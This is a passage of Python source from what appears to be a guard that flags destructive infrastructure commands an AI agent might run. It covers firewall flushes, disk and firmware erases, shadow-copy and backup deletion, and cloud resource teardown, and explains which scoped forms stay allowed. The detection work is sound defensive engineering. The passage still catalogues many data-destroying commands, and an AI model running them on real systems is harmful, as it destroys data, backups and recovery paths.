        hits.append("infra_destroy")
    if cmd == "gcloud" and not dry_run \
            and sub[:2] == ["storage", "rsync"] and any(
                a.startswith("--delete-unmatched-destination")
                for a in sub):
        hits.append("infra_destroy")
    if cmd == "azcopy" and not dry_run \
            and sub[:1] == ["sync"] and any(
                a == "--delete-destination=true"
                or (a == "--delete-destination"
                    and args[args.index(a) + 1:
                             args.index(a) + 2] == ["true"])
                for a in sub):
        hits.append("infra_destroy")
    if cmd == "s3cmd" and not dry_run \
            and sub[:1] == ["sync"] \
            and "--delete-removed" in sub:
        hits.append("infra_destroy")
    if cmd == "mc" and not dry_run \
            and sub[:1] == ["mirror"] and "--remove" in sub:
        hits.append("infra_destroy")
    if cmd == "b2" and not dry_run \
            and sub[:1] == ["sync"] and "--delete" in sub:
        hits.append("infra_destroy")
    # Compose down with volumes deletes the named volumes
    # the stack declares, the same data docker volume rm
    # takes. Plain down (containers and networks only) and
    # --rmi stay allowed.
    compose_rest = []
    if cmd in ("docker", "podman", "nerdctl", "finch") \
            and sub[:1] == ["compose"]:
        compose_rest = _skip_runner_flags(
            sub[1:], _COMPOSE_GLOBAL_VALUE_FLAGS)
    elif cmd in ("docker-compose", "podman-compose"):
        compose_rest = sub
    if compose_rest[:1] == ["down"] and (
            "--volumes" in compose_rest or any(
                a.startswith("-") and not a.startswith("--")
                and "v" in a[1:] for a in compose_rest[1:])):
        hits.append("infra_destroy")
    # zfs receive -F force-rolls the target dataset back to
    # the received snapshot, destroying newer snapshots and
    # local changes. A plain receive and the -n dry run
    # stay allowed.
    if cmd == "zfs" and sub[:1] in (["receive"], ["recv"]):
        zfs_short, _ = _short_flags(sub[1:])
        if "F" in zfs_short and "n" not in zfs_short:
            hits.append("infra_destroy")
    # Whole-schedule, whole-firewall, and whole-home deletion
    # on the local host, plus the two remaining mirror forms.
    # crontab -r removes a user's entire schedule with no
    # backup; iptables/nft flush and ufw reset drop every
    # rule in scope at once; userdel -r and deluser
    # --remove-home take the home directory with the account;
    # kill with target -1 signals every process the caller
    # may kill; unison -force and lftp mirror --delete make
    # one side match the other by deleting the difference.
    # Scoped forms stay allowed: listing or editing a
    # crontab, deleting one firewall rule, ufw disable
    # (rules survive), removing an account without its home,
    # signalling one pid (kill -1 <pid> is SIGHUP, and
    # signal 0 only probes), and plain unison/lftp mirror
    # without the delete option.
    if cmd == "crontab" and "r" in short:
        hits.append("infra_destroy")
    if cmd.split("-")[0] in ("iptables", "ip6tables",
                             "arptables", "ebtables") and (
            "F" in short or any(
                a == "--flush" or a.startswith("--flush=")
                for a in args)):
        hits.append("infra_destroy")
    if cmd == "nft" and (sub[:1] == ["flush"] or (
            sub[:1] == ["delete"]
            and sub[1:2] in (["table"], ["chain"]))):
        hits.append("infra_destroy")
    if cmd == "ufw" and "reset" in args:
        hits.append("infra_destroy")
    if cmd == "userdel" and ("r" in short or "remove" in longs):
        hits.append("infra_destroy")
    if cmd == "deluser" and any(
            a in ("--remove-home", "--remove-all-files")
            for a in args):
        hits.append("infra_destroy")
    if cmd == "kill" and len(args) >= 2 and args[-1] == "-1" \
            and args[0] not in ("-0", "--signal=0") \
            and not (args[0] in ("-s", "--signal")
                     and args[1:2] == ["0"]):
        hits.append("infra_destroy")
    if cmd == "unison" and any(
            a == "-force" or a.startswith("-force=")
            for a in args):
        hits.append("infra_destroy")
    if cmd == "lftp" and re.search(
            r"\bmirror\b[^;]*--(?:delete|Remove-source-files)\b",
            " ".join(args)):
        hits.append("infra_destroy")
    # Whole-host and whole-user teardown on the local box:
    # ip flush drops every address/route/neighbour/rule in
    # scope and link delete removes the interface itself,
    # umount/swapoff -a detach every mount and swap area,
    # journalctl --vacuum-* deletes archived journal history
    # down to the bound, recursive wipe/srm secure-deletes a
    # whole tree, kubectl drain with --delete-emptydir-data
    # destroys pod-local data cluster-node-wide, loginctl
    # terminate/kill-user and terminate-seat end every
    # session in scope, and pkill/killall -u signals every
    # process a user owns. Scoped forms stay allowed: show
    # forms and deleting one address, one mount or swap
    # area, journal reads and --rotate (history survives),
    # one secure-deleted file, a plain drain (emptyDir pods
    # block it), terminating one session, and signalling
    # processes by one name.
    if cmd == "ip" and len(sub) >= 2 and (
            (sub[1] == "flush" and sub[0] in (
                "a", "addr", "address", "r", "route", "n",
                "neigh", "neighbour", "neighbor", "rule",
                "mroute"))
            or sub[:2] in (["link", "delete"], ["link", "del"])):
        hits.append("infra_destroy")
    if cmd in ("umount", "swapoff") and (
            "a" in short or "all" in longs):
        hits.append("infra_destroy")
    if cmd == "journalctl" and any(
            a.startswith("vacuum-") for a in longs):
        hits.append("infra_destroy")
    if cmd in ("wipe", "srm") and (
            short & {"r", "R"} or "recursive" in longs):
        hits.append("infra_destroy")
    if cmd in ("kubectl", "oc") and sub[:1] == ["drain"] \
            and not dry_run and any(
                a.startswith("--delete-emptydir-data")
                and not a.endswith("=false") for a in sub):
        hits.append("infra_destroy")
    if cmd == "loginctl" and sub[:1] in (
            ["terminate-user"], ["kill-user"],
            ["terminate-seat"]):
        hits.append("infra_destroy")
    if cmd in ("pkill", "killall") and (
            "u" in short or any(
                a.startswith(("--uid", "--euid", "--user"))
                for a in args)):
        hits.append("infra_destroy")
    # The remaining whole-scope host teardown: deleting a
    # network namespace (or every one with -all) and flushing
    # every IPsec state/policy, bridge FDB, or root qdisc
    # drops the networking state wholesale; losetup -D,
    # dmsetup remove_all, and mdadm --stop --scan detach
    # every loop device, device-mapper device, or RAID array
    # at once; zpool destroy deletes the pool and every
    # dataset in it; flatpak uninstall --all removes every
    # app; nix-collect-garbage -d and guix gc
    # --delete-generations delete the rollback generations
    # along with the garbage; lxc/incus delete removes the
    # instance and its disk like the other VM managers.
    # Scoped forms stay allowed: list/show forms, detaching
    # one loop device, removing one dm device, stopping one
    # array, zpool export (import brings it back), one
    # flatpak app, plain garbage collection without
    # generation deletion, terminating one named machine
    # (power only, the guest survives), locking sessions
    # (reversible), and systemctl kill on one unit. The
    # systemctl kill --all spelling is not a whole-scope
    # form: --all is a list/show flag and kill needs a unit.
    if cmd == "ip" and (
            sub[:2] in (["netns", "delete"], ["netns", "del"])
            or sub[:3] in (["xfrm", "state", "flush"],
                           ["xfrm", "policy", "flush"])):
        hits.append("infra_destroy")
    if cmd == "bridge" and sub[:2] == ["fdb", "flush"]:
        hits.append("infra_destroy")
    if cmd == "tc" and sub[:2] in (["qdisc", "del"],
                                   ["qdisc", "delete"]) \
            and "root" in sub:
        hits.append("infra_destroy")
    if cmd == "losetup" and ("D" in short
                             or "detach-all" in longs):
        hits.append("infra_destroy")
    if cmd == "dmsetup" and sub[:1] == ["remove_all"]:
        hits.append("infra_destroy")
    if cmd == "mdadm" and {"stop", "scan"} <= set(longs):
        hits.append("infra_destroy")
    if cmd == "zpool" and sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    if cmd == "flatpak" and sub[:1] in (["uninstall"],
                                        ["remove"]) \
            and "all" in longs:
        hits.append("infra_destroy")
    if cmd == "nix-collect-garbage" and (
            "d" in short or "delete-old" in longs):
        hits.append("infra_destroy")
    if cmd == "guix" and sub[:1] == ["gc"] and (
            "d" in short or any(
                a.startswith("delete-generations")
                for a in longs)):
        hits.append("infra_destroy")
    if cmd in ("lxc", "incus") and (
            sub[:1] == ["delete"]
            or sub[:2] == ["project", "delete"]):
        hits.append("infra_destroy")
    # The firewall and host-state remnants of the same class:
    # nft delete ruleset drops every table at once, ipset
    # destroy/flush empties every set (or the named set whole),
    # conntrack -F flushes the whole connection table, and
    # iptables -X deletes user chains; iw dev del removes the
    # wireless interface like ip link delete, nmcli connection
    # delete removes the saved profile with its credentials and
    # device delete the virtual device, xe vm-destroy and
    # vm-uninstall delete the XenServer VM and its disks, snap
    # remove --purge deletes the data snapshot a plain remove
    # keeps for restore, and tmpwatch/tmpreaper at zero age is
    # a whole-directory delete wearing a janitor's uniform.
    # Scoped forms stay allowed: list/show reads, deleting one
    # ipset entry or one firewall rule, a scoped conntrack
    # delete, snap remove without --purge, tmpwatch at a real
    # age or in test mode, and cache purges (pip cache purge,
    # conda clean --all, docker builder prune, crictl rmi
    # --prune), which only remove rebuildable objects like
    # docker image prune without volumes.
    if cmd == "nft" and sub[:2] in (["delete", "ruleset"],
                                    ["destroy", "ruleset"]):
        hits.append("infra_destroy")
    if cmd == "ipset" and (
            sub[:1] in (["destroy"], ["flush"])
            or short & {"X", "F"}
            or {"destroy", "flush"} & set(longs)):
        hits.append("infra_destroy")
    if cmd == "conntrack" and (
            "F" in short or "flush" in longs):
        hits.append("infra_destroy")
    if cmd in ("iptables", "ip6tables", "iptables-legacy",
               "ip6tables-legacy") and (
            "X" in short or "delete-chain" in longs):
        hits.append("infra_destroy")
    if cmd == "iw" and len(sub) >= 2 and sub[-1] == "del":
        hits.append("infra_destroy")
    if cmd == "nmcli" and sub[:2] in (
            ["connection", "delete"], ["con", "delete"],
            ["device", "delete"], ["dev", "delete"]):
        hits.append("infra_destroy")
    if cmd == "xe" and sub[:1] in (["vm-destroy"],
                                   ["vm-uninstall"]):
        hits.append("infra_destroy")
    if cmd == "snap" and sub[:1] == ["remove"] \
            and "purge" in longs:
        hits.append("infra_destroy")
    if cmd in ("tmpwatch", "tmpreaper") \
            and "t" not in short and "test" not in longs:
        # The age is the first positional once the value flags
        # are skipped; zero age deletes regardless of mtime.
        pos = []
        skip_next = False
        for a in args:
            if skip_next:
                skip_next = False
                continue
            if a in ("-c", "--conf", "-x", "--exclude",
                     "-X", "--exclude-pattern", "-e",
                     "--exclude-path", "--config"):
                skip_next = True
            elif not a.startswith("-"):
                pos.append(a)
        if pos and re.fullmatch(r"0+[mhd]?", pos[0]):
            hits.append("infra_destroy")
    # Certificate, DNS-zone, and trust-store destruction, plus
    # whole-ruleset firewall file loads: acme.sh --remove and
    # --revoke delete or revoke the cert like certbot delete,
    # step ca certificate revoke revokes it at the CA, vault
    # lease revoke -prefix mass-revokes every lease under the
    # prefix, etcdctl snapshot restore overwrites the cluster
    # data directory with the snapshot, knotc zone-purge,
    # pdnsutil delete-zone, and rndc delzone delete the zone,
    # iptables-restore and nft -f replace the whole ruleset
    # from a file, semanage fcontext -D deletes every local
    # file-context customization, veritysetup and
    # integritysetup format overwrite the device metadata,
    # tpm2_clear destroys TPM ownership and every sealed key,
    # sbctl remove-keys and mokutil --reset wipe the secure
    # boot key stores, and flashrom -w/-E writes or erases
    # the firmware itself. Scoped forms stay allowed: list
    # and status reads, renewing a cert, revoking one lease,
    # saving or checking a snapshot, flushing a zone journal
    # to its file, a noflush or test firewall load, an nft
    # check-only load, reading firmware back, and DNS cache
    # flushes, which only drop rebuildable cache like the
    # other cache purges. ip route del default is one scoped
    # reversible route and stays allowed like deleting one
    # address.
    if cmd == "acme.sh" and {"remove", "revoke"} & set(longs):
        hits.append("infra_destroy")
    if cmd == "step" and sub[:3] == ["ca", "certificate",
                                     "revoke"]:
        hits.append("infra_destroy")
    if cmd == "vault" and sub[:2] == ["lease", "revoke"] and any(
            a in ("-prefix", "--prefix")
            or (a.startswith(("-prefix=", "--prefix="))
                and not a.endswith("=false"))
            for a in args):
        hits.append("infra_destroy")
    # vault token revoke -mode path deletes every token
    # created from the given auth path prefix, children
    # included, like lease revoke -prefix for leases. One
    # token, -mode orphan, -self, and lookup stay allowed.
    if cmd == "vault" and sub[:2] == ["token", "revoke"] and any(
            a in ("-mode=path", "--mode=path")
            or (a in ("-mode", "--mode")
                and i + 1 < len(args) and args[i + 1] == "path")
            for i, a in enumerate(args)):
        hits.append("infra_destroy")
    if cmd == "etcdctl" and sub[:2] == ["snapshot", "restore"]:
        hits.append("infra_destroy")
    if cmd == "knotc" and sub[:1] == ["zone-purge"]:
        hits.append("infra_destroy")
    if cmd == "pdnsutil" and sub[:1] == ["delete-zone"]:
        hits.append("infra_destroy")
    if cmd == "rndc" and sub[:1] == ["delzone"]:
        hits.append("infra_destroy")
    if cmd in ("iptables-restore", "ip6tables-restore") and not (
            "noflush" in longs or "test" in longs
            or short & {"n", "t"}):
        hits.append("infra_destroy")
    if cmd == "nft" and ("f" in short or "file" in longs) \
            and not ("c" in short or "check" in longs):
        hits.append("infra_destroy")
    if cmd == "semanage" and sub[:1] == ["fcontext"] \
            and "D" in short:
        hits.append("infra_destroy")
    if cmd in ("veritysetup", "integritysetup") \
            and sub[:1] == ["format"]:
        hits.append("infra_destroy")
    if cmd == "tpm2_clear":
        hits.append("infra_destroy")
    if cmd == "sbctl" and sub[:1] == ["remove-keys"]:
        hits.append("infra_destroy")
    if cmd == "mokutil" and "reset" in longs:
        hits.append("infra_destroy")
    if cmd == "flashrom" and (
            short & {"w", "E"}
            or {"write", "erase"} & set(longs)):
        hits.append("infra_destroy")
    # Whole-device erase below the mkfs/wipefs forms already
    # covered: nvme format and sanitize erase the namespace
    # or device, delete-ns removes the namespace itself,
    # hdparm --security-erase(-enhanced) is the ATA secure
    # erase, and vmrun deleteVM deletes the VM and its disks
    # like VBoxManage unregistervm --delete. Scoped forms
    # stay allowed: list/id/smart reads, hdparm identify and
    # timing, vmrun list/stop, and virsh destroy, which only
    # powers the guest off. oras has no repo delete command
    # (repo ls/tags only), so nothing to gate there.
    if cmd == "nvme" and sub[:1] in (
            ["format"], ["sanitize"], ["delete-ns"]):
        hits.append("infra_destroy")
    if cmd == "hdparm" and {
            "security-erase",
            "security-erase-enhanced"} & set(longs):
        hits.append("infra_destroy")
    if cmd == "vmrun" and sub[:1] == ["deleteVM"]:
        hits.append("infra_destroy")
    # macOS whole-device erase, the diskutil counterpart of
    # the mkfs/nvme forms above: eraseDisk/eraseVolume write a
    # fresh empty filesystem, partitionDisk and mergePartitions
    # rewrite the partition map over existing volumes,
    # reformat erases in place, secureErase/zeroDisk/
    # randomDisk overwrite the media, and the apfs
    # deleteContainer/deleteVolume/deleteVolumeGroup/
    # eraseVolume verbs destroy the container or volume with
    # its data (createContainer turns a partition into an
    # empty container, erasing what was there). Verbs are
    # case-insensitive, `ap` aliases `apfs`, and a leading
    # `quiet` word hides the verb from a naive subcommand
    # read. asr restore --erase erases the target volume
    # before imaging onto it. Scoped forms stay allowed:
    # list/info/verify reads, mount/unmount/eject/rename, one
    # APFS snapshot delete, addVolume, secureErase freespace
    # (free space only), and asr info/imagescan.
    if cmd == "diskutil":
        verbs = [t.lower() for t in sub]
        if verbs[:1] == ["quiet"]:
            verbs = verbs[1:]
        if verbs and verbs[0] in (
                "erasedisk", "erasevolume", "partitiondisk",
                "mergepartitions", "reformat", "secureerase",
                "zerodisk", "randomdisk") and not (
                verbs[0] == "secureerase"
                and verbs[1:2] == ["freespace"]):
            hits.append("infra_destroy")
        if verbs[:1] in (["apfs"], ["ap"]) and verbs[1:2] and \
                verbs[1] in (
                    "deletecontainer", "deletevolume",
                    "deletevolumegroup", "erasevolume",
                    "createcontainer"):
            hits.append("infra_destroy")
    if cmd == "asr" and sub[:1] == ["restore"] and (
            "--erase" in args or "-erase" in args):
        hits.append("infra_destroy")
    # Windows whole-volume erase and recovery destruction,
    # the counterparts of the mkfs/diskutil forms above:
    # format writes a fresh filesystem over a drive letter,
    # the Storage cmdlets format a volume, clear a disk, or
    # delete a partition with its volume, cipher /w and
    # manage-bde -wipefreespace overwrite free space, and
    # the recovery layer goes with vssadmin/wmic shadow-copy
    # deletion, wbadmin backup/catalog deletion or disable,
    # bcdedit entry deletion and recovery-disable settings,
    # reagentc /disable, and dism /resetbase, which removes
    # the component backups an uninstall would need. Names
    # match case-insensitively with .exe/.com suffixes and
    # glued drive-letter paths (see _windows_command).
    # Scoped forms stay allowed: list/get/enum/info reads,
    # creating a shadow copy or a backup, deleting one
    # named or oldest shadow copy, cipher encryption,
    # Initialize-Disk on a raw disk, New-Partition,
    # Remove-PartitionAccessPath (drive letter only), and
    # the Format-Table display cmdlet.
    win = _windows_command(cmd)
    if win:
        low = [a.lower() for a in args]
        if win == "format" and any(
                re.fullmatch(r"[a-z]:", a) for a in low):
            hits.append("infra_destroy")
        if win in ("format-volume", "clear-disk",
                   "remove-partition"):
            hits.append("infra_destroy")
        if win == "cipher" and any(
                a.startswith("/w") for a in low):
            hits.append("infra_destroy")
        if win == "vssadmin" and (
                low[:2] == ["delete", "shadowstorage"]
                or (low[:2] == ["delete", "shadows"]
                    and not any(a == "/oldest"
                                or a.startswith("/shadow")
                                for a in low))):
            hits.append("infra_destroy")
        if win == "wbadmin" and low[:1] in (
                ["delete"], ["disable"]):
            hits.append("infra_destroy")
        if win == "bcdedit" and (
                "/delete" in low
                or any(a == "recoveryenabled"
                       and low[i + 1:i + 2] == ["no"]
                       for i, a in enumerate(low))
                or any(a == "bootstatuspolicy"
                       and low[i + 1:i + 2]
                       == ["ignoreallfailures"]
                       for i, a in enumerate(low))):
            hits.append("infra_destroy")
        if win == "wmic" and low[:2] == ["shadowcopy", "delete"]:
            hits.append("infra_destroy")
        if win == "dism" and "/resetbase" in low:
            hits.append("infra_destroy")
        if win == "reagentc" and "/disable" in low:
            hits.append("infra_destroy")
        if win == "manage-bde" and "-wipefreespace" in low:
            hits.append("infra_destroy")
        # Windows admin teardown beside the erase forms
        # above: deleting a scheduled task, a registry key
        # tree, or a local user/group membership has no
        # undo and can take the backup job, the service
        # config, or the admin account with it. Query,
        # create, add, export, and disable forms stay
        # allowed: they read, build, or reversibly pause.
        if win == "schtasks" and "/delete" in low:
            hits.append("infra_destroy")
        if win == "reg" and low[:1] == ["delete"]:
            hits.append("infra_destroy")
        if win == "net" and low[:1] in (
                ["user"], ["localgroup"], ["group"]) \
                and "/delete" in low:
            hits.append("infra_destroy")
        # Hyper-V Remove-VM deletes the VM configuration
        # and merges its checkpoints into the disks; the
        # -WhatIf preview deletes nothing and stays allowed,
        # as do Get-VM reads.
        if win == "remove-vm" and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzApiManagement deletes the whole API
        # Management service, the PowerShell spelling of
        # az apim delete; -WhatIf previews and stays
        # allowed, as do Get-AzApiManagement reads.
        if win == "remove-azapimanagement" \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzFrontDoorCdnProfile, Remove-AzFrontDoor,
        # and Remove-AzFrontDoorWafPolicy delete the whole
        # Front Door profile (with every endpoint, origin,
        # and custom domain), the classic Front Door, or
        # its WAF policy, the PowerShell spellings of the
        # az afd / front-door deletes; -WhatIf previews and
        # scoped origin/route/content deletes stay allowed.
        if win in ("remove-azfrontdoorcdnprofile",
                   "remove-azfrontdoor",
                   "remove-azfrontdoorwafpolicy") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzApplicationGateway deletes the whole
        # gateway with its listeners and backend pools,
        # and Remove-AzApplicationGatewayFirewallPolicy
        # deletes the whole WAF policy, the PowerShell
        # spellings of the az network application-gateway
        # deletes; -WhatIf previews and Get- reads stay
        # allowed.
        if win in ("remove-azapplicationgateway",
                   "remove-azapplicationgateway"
                   "firewallpolicy") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzFirewall deletes the whole Azure
        # Firewall and Remove-AzFirewallPolicy deletes
        # the whole firewall policy, the PowerShell
        # spellings of the az network firewall deletes;
        # -WhatIf previews and Get- reads stay allowed.
        if win in ("remove-azfirewall",
                   "remove-azfirewallpolicy") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzBastion deletes the whole Bastion host
        # and Remove-AzNatGateway deletes the whole NAT
        # gateway, the PowerShell spellings of the az
        # network bastion / nat gateway deletes; -WhatIf
        # previews and Get- reads stay allowed.
        if win in ("remove-azbastion",
                   "remove-aznatgateway") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzVirtualNetworkGateway deletes the
        # whole VPN/ExpressRoute virtual network gateway
        # and Remove-AzExpressRouteCircuit deletes the
        # whole ExpressRoute circuit, the PowerShell
        # spellings of the az network vnet-gateway /
        # express-route deletes; -WhatIf previews, scoped
        # connection deletes, and Get- reads stay allowed.
        if win in ("remove-azvirtualnetworkgateway",
                   "remove-azexpressroutecircuit") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzVpnGateway deletes the whole Virtual
        # WAN site-to-site VPN gateway (with its attached
        # connections under -Force) and
        # Remove-AzExpressRouteGateway deletes the whole
        # hub ExpressRoute gateway with its attached
        # connections; -WhatIf previews, scoped connection
        # deletes, and Get- reads stay allowed.
        if win in ("remove-azvpngateway",
                   "remove-azexpressroutegateway") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzRouteServer deletes the whole Azure
        # Route Server with all its BGP peerings, the
        # PowerShell spelling of az network routeserver
        # delete; -WhatIf previews, single peering
        # deletes, and Get- reads stay allowed.
        if win == "remove-azrouteserver" \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzTrafficManagerProfile deletes the
        # whole Traffic Manager profile, so its DNS name
        # stops resolving to every endpoint, the
        # PowerShell spelling of az network
        # traffic-manager profile delete; -WhatIf
        # previews, single endpoint deletes, and Get-
        # reads stay allowed.
        if win == "remove-aztrafficmanagerprofile" \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzDnsZone and Remove-AzPrivateDnsZone
        # delete the whole public or private DNS zone
        # with every record in it, the PowerShell
        # spellings of the az network dns / private-dns
        # zone deletes; -WhatIf previews, single
        # record-set deletes, and Get- reads stay
        # allowed.
        if win in ("remove-azdnszone",
                   "remove-azprivatednszone") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-AzAppConfigurationStore deletes the whole
        # Azure App Configuration store with every key and
        # feature flag in it, and
        # Clear-AzAppConfigurationDeletedStore permanently
        # purges a soft-deleted store, the PowerShell
        # spellings of az appconfig delete / purge;
        # -WhatIf previews, single key deletes, recover
        # forms, and Get- reads stay allowed.
        if win in ("remove-azappconfigurationstore",
                   "clear-azappconfigurationdeletedstore") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Remove-Az*DeploymentStack with -ActionOnUnmanage
        # DeleteAll/DeleteResources deletes the managed
        # resources (DeleteAll takes the managed resource
        # groups too), the PowerShell spelling of az stack
        # delete; DetachAll only detaches, -WhatIf previews,
        # and Get- reads stay allowed.
        if win in (
                "remove-azresourcegroupdeploymentstack",
                "remove-azsubscriptiondeploymentstack",
                "remove-azmanagementgroupdeploymentstack") \
                and "-whatif" not in low and any(
                    a in ("-actiononunmanage:deleteall",
                          "-actiononunmanage:deleteresources")
                    or (a == "-actiononunmanage"
                        and low[i + 1:i + 2]
                        and low[i + 1] in (
                            "deleteall", "deleteresources"))
                    for i, a in enumerate(low)):
            hits.append("infra_destroy")
        # Disable-AzSubscription cancels the whole Azure
        # subscription, the PowerShell spelling of az
        # account subscription cancel; -WhatIf previews
        # and Get-AzSubscription reads stay allowed.
        if win == "disable-azsubscription" \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Snapshot and managed image removal in
        # PowerShell: Remove-AzSnapshot, Remove-AzImage,
        # and Remove-EC2Snapshot delete the recovery
        # point or machine image itself, the spellings
        # of az snapshot/image delete and aws ec2
        # delete-snapshot. Unregister-EC2Image only
        # destroys data with -DeleteAssociatedSnapshot
        # true; plain deregistration keeps the snapshot
        # and stays allowed, as do -WhatIf previews and
        # Get- reads.
        if win in ("remove-azsnapshot", "remove-azimage",
                   "remove-ec2snapshot") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # Compute Gallery version removal in PowerShell:
        # Remove-AzGalleryImageVersion deletes the image
        # version itself (permanent when the gallery has
        # soft delete off, and always with
        # -BypassSoftDelete), and
        # Remove-AzGalleryApplicationVersion deletes a VM
        # Apps version, which has no soft-delete recovery
        # at all. Empty-container Remove-AzGallery and
        # definition deletes, -WhatIf previews, restore
        # forms, and Get- reads stay allowed.
        if win in ("remove-azgalleryimageversion",
                   "remove-azgalleryapplicationversion") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        # VM removal in PowerShell: Remove-AzVM deletes
        # the VM resource, the spelling of az vm delete
        # (attached disks follow their delete options).
        # -WhatIf previews and Get- reads stay allowed.
        if win == "remove-azvm" and "-whatif" not in low:
            hits.append("infra_destroy")
        # Instance and disk removal in PowerShell:
        # Remove-EC2Instance terminates the instance
        # (DeleteOnTermination volumes go with it),
        # Remove-EC2Volume and Remove-AzDisk delete the
        # primary volume/disk copy, the spellings of
        # aws ec2 terminate-instances / delete-volume
        # and az disk delete. Stop-EC2Instance only
        # destroys with -Terminate; a plain stop is
        # reversible and stays allowed, as do -WhatIf
        # previews and Get- reads.
        if win in ("remove-ec2instance", "remove-ec2volume",
                   "remove-azdisk") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        if win == "stop-ec2instance" \
                and "-whatif" not in low and any(
                    a == "-terminate"
                    or a.startswith("-terminate:")
                    for a in low):
            hits.append("infra_destroy")
        # NIC and public-IP removal in PowerShell:
        # Remove-AzNetworkInterface and
        # Remove-EC2NetworkInterface delete the
        # interface holding the private-IP reservations
        # and public-IP association, and
        # Remove-AzPublicIpAddress and Remove-EC2Address
        # release the public address itself back to the
        # pool, the spellings of az network nic /
        # public-ip delete and aws ec2
        # delete-network-interface / release-address.
        # The address is the asset DNS and allowlists
        # pin to and recovery is not guaranteed.
        # Dissociate forms only move the association and
        # stay allowed, as do -WhatIf previews and Get-
        # reads.
        if win in ("remove-aznetworkinterface",
                   "remove-azpublicipaddress",
                   "remove-ec2address",
                   "remove-ec2networkinterface") \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        if win == "unregister-ec2image" \
                and "-whatif" not in low and any(
                    a in ("-deleteassociatedsnapshot:$true",
                          "-deleteassociatedsnapshot:true")
                    or (a == "-deleteassociatedsnapshot"
                        and low[i + 1:i + 2]
                        and low[i + 1] in ("$true", "true"))
                    for i, a in enumerate(low)):
            hits.append("infra_destroy")
        # Backup-protection removal with its recovery
        # points: Disable-AzRecoveryServicesBackup-
        # Protection only destroys data with
        # -RemoveRecoveryPoints, and Remove-AzRecovery-
        # ServicesBackupRecoveryPoint deletes one point
        # outright, matching aws backup delete-recovery-
        # point. Plain disable, -WhatIf previews, and
        # Get- reads stay allowed.
        if win == "disable-azrecoveryservices" \
                "backupprotection" \
                and "-removerecoverypoints" in low \
                and "-whatif" not in low:
            hits.append("infra_destroy")
        if win == "remove-azrecoveryservices" \
                "backuprecoverypoint" \
                and "-whatif" not in low:
            hits.append("infra_destroy")
    # Partition-table, pool-label, and keyslot destruction
    # below the mkfs/wipefs forms already covered: sgdisk
    # --zap-all/-Z and --clear/-o wipe or empty the GPT and
    # --delete/-d removes a partition, sfdisk --delete
    # removes one partition or every one when no number is
    # given, parted rm removes a partition and mklabel
    # writes a fresh label over the old table, zpool
    # labelclear clears the pool label off a device,
    # cryptsetup luksRemoveKey and luksKillSlot destroy a
    # LUKS keyslot like luksErase destroys the header,
    # fscrypt purge removes every fscrypt protector and
    # metadata record on the filesystem, and istioctl
    # uninstall removes the mesh control plane (--purge
    # takes the CRDs too). Scoped forms stay allowed:
    # print/list/dump/status reads, a GPT backup, adding a
    # LUKS key, importing a pool, a labelclear dry run, an
    # istioctl uninstall dry run, and linkerd uninstall,
    # which only prints manifests and deletes nothing on
    # its own.
    if cmd == "sgdisk" and (
            short & {"Z", "o", "d"}
            or {"zap-all", "clear", "delete"} & set(longs)):
        hits.append("infra_destroy")
    if cmd == "sfdisk" and "delete" in longs:
        hits.append("infra_destroy")
    if cmd == "parted" and {"rm", "mklabel"} & set(sub[1:]):
        hits.append("infra_destroy")
    if cmd == "zpool" and sub[:1] == ["labelclear"] \
            and "n" not in short:
        hits.append("infra_destroy")
    if cmd == "cryptsetup" and sub[:1] in (
            ["luksRemoveKey"], ["luksKillSlot"]):
        hits.append("infra_destroy")
    if cmd == "fscrypt" and sub[:1] == ["purge"]:
        hits.append("infra_destroy")
    if cmd == "istioctl" and sub[:1] == ["uninstall"] \
            and not dry_run:
        hits.append("infra_destroy")
    # Whole-cluster teardown below the cloud cluster deletes
    # already covered: kubeadm reset reverts the node and
    # removes its certs and stacked etcd data, the k3s and
    # rke2 uninstall scripts remove the cluster and its data
    # directory, microk8s/k0s/k0sctl reset wipe cluster
    # state, openshift-install destroy cluster and kops
    # delete cluster --yes destroy the cloud resources (kops
    # without --yes only previews), linode-cli lke
    # cluster-delete deletes the managed cluster, and
    # kubectl/oc delete -f/-k deletes every resource in the
    # manifest or kustomization, which is also how a linkerd
    # uninstall pipe takes the mesh out. Scoped forms stay
    # allowed: init/join/version/status/stop reads, a kops
    # preview, apply -f, a manifest delete dry run, and one
    # named workload delete.
    if cmd in ("k3s-uninstall.sh", "k3s-agent-uninstall.sh",
               "rke2-uninstall.sh"):
        hits.append("infra_destroy")
    if cmd in ("kubeadm", "microk8s", "k0s", "k0sctl") \
            and sub[:1] == ["reset"]:
        hits.append("infra_destroy")
    if cmd == "openshift-install" \
            and sub[:2] == ["destroy", "cluster"]:
        hits.append("infra_destroy")
    if cmd == "kops" and sub[:2] == ["delete", "cluster"] \
            and ("--yes" in sub or "-y" in sub):
        hits.append("infra_destroy")
    if cmd == "linode-cli" \
            and sub[:2] == ["lke", "cluster-delete"]:
        hits.append("infra_destroy")
    if cmd in ("kubectl", "oc") and sub[:1] == ["delete"] \
            and not dry_run and any(
                a in ("-f", "-k", "--filename", "--kustomize")
                or a.startswith(("--filename=", "--kustomize="))
                or (len(a) > 2 and a[:2] in ("-f", "-k"))
                for a in sub[1:]):
        hits.append("infra_destroy")
    # Whole-store / whole-project deletion through the alternate
    # clients an agent reaches for after the provider CLI: the
    # bucket, project, or collection itself, not one object in
    # it. Scoped forms stay allowed: one object or document, an
    # empty-bucket remove without the force/recursive spelling,
    # a single deployment or env var, and read forms.
    if cmd == "rclone" and sub[:1] == ["delete"] and not dry_run:
        # rclone delete empties the whole path; deletefile is
        # the one-object form.
